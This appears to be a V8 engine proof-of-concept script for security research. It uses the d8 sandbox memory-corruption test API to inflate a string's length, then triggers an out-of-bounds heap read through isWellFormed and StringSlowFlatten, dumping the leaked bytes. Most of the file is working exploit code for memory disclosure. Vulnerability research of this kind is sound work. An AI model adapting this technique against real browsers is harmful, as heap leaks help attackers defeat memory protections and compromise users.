// Controlled experiment: cross-sandbox heap read through StringSlowFlatten.
//
// Build used here has the sandbox memory-corruption API enabled but the
// test-only ExternalStringsCage disabled, so read() keeps its characters on
// the normal C++ heap exactly like a production build, and no ASan redzone
// stops the over-read.
if (typeof Sandbox !== 'object' ||
    typeof Sandbox.corruptObjectField !== 'function') {
  throw new Error('requires sandbox memory-corruption API');
}

const A = read('pocs/leak-a-776024191.txt');
const B = read('pocs/leak-b-776024191.txt');
const C = read('pocs/leak-c-776024191.txt');
print('A.len=' + A.length + ' addr=' + Sandbox.getAddressOf(A));
print('B.len=' + B.length + ' addr=' + Sandbox.getAddressOf(B));
print('C.len=' + C.length + ' addr=' + Sandbox.getAddressOf(C));
%DebugPrint(A);

// 0x800 keeps isWellFormed on the two-byte slow path so Flatten() runs.
const root = '\u0800' + A;
const EXACT = 4096;
const OVER = 256;
Sandbox.corruptObjectField(root, 'length', 1 + EXACT + OVER);
print('CORRUPTED root.length=' + (1 + EXACT + OVER));

const r = String.prototype.isWellFormed.call(root);
print('RETURNED ' + r + ' root.length=' + root.length);

function byteAt(i) { return root.charCodeAt(EXACT + i) & 0xff; }
function hex2(v) { return (v < 16 ? '0' : '') + v.toString(16); }

let hex = [];
let asc = '';
for (let i = 0; i < OVER; i++) {
  const c = byteAt(i);
  hex.push(hex2(c));
  asc += (c >= 0x20 && c < 0x7f) ? String.fromCharCode(c) : '.';
}
print('LEAK_HEX=' + hex.join(''));
print('LEAK_ASCII=' + asc);

let words = [];
for (let w = 0; w < (OVER >> 3); w++) {
  let v = 0n;
  for (let k = 7; k >= 0; k--) {
    v = (v << 8n) | BigInt(byteAt(w * 8 + k));
  }
  words.push('0x' + v.toString(16));
}
print('LEAK_WORDS=' + words.join(' '));
